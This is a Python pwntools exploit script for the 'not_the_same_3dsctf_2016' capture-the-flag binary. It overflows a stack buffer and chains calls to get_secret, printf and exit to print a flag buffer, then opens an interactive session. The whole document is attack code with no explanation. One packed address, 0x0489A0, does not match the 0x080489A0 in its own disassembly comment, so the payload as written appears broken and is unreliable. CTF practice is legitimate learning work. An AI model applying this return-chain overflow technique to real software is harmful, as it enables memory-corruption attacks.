from pwn import *
context(log_level = 'debug')

file_ = r"E:\ctf\CTF2\PWN\not_the_same_3dsctf_2016\d5288a1ad6a1d3fb49a4612cdfb0d8ee8cfc2c54bfe0d7a4589806425742638d"

# get_secret	.text	080489A0	0000003F	0000001C		R	.	.	.	.	.	.	T	.	.

'''
    .bss:080ECA2D                 public fl4g
    .bss:080ECA2D fl4g            db    ? ;               ; DATA XREF: get_secret+26↑o
'''

elf = ELF(file_)
q = process(file_)
printf_ = elf.symbols["printf"]

# exit	.text	0804E660	00000015	0000000C	00000004	.	.	.	.	.	.	.	T	.	.

exit_ = elf.symbols["exit"]

payload = b'a' * (0x2D) + p32(0x0489A0) + p32(printf_) + p32(exit_) + p32(0x80ECA2D)

q.sendline(payload)
q.interactive()